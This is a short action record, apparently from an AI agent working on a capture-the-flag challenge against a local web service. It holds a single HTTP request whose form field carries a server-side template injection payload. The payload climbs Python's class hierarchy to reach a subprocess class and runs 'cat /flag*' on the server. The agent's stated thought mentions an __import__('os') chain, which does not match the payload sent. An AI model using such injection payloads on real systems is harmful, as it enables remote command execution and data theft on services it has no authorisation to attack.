# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 上一个payload链失败，换用__import__('os')链执行命令

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check response for flag content","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","keyword":"flag","method":"POST","post-params":"name={{''.__class__.__mro__[1].__subclasses__()[401]('cat /flag*',shell=True,stdout=-1).communicate()[0]}}\u0026email=test@test.com\u0026phone=1234567890\u0026experience=5\u0026license=ABC123","redirect-times":3,"timeout":10,"url":"http://127.0.0.1:32855/submit"},"human_readable_thought":"上一个payload链失败，换用__import__('os')链执行命令","identifier":"ssti_rce_import_os"}
```

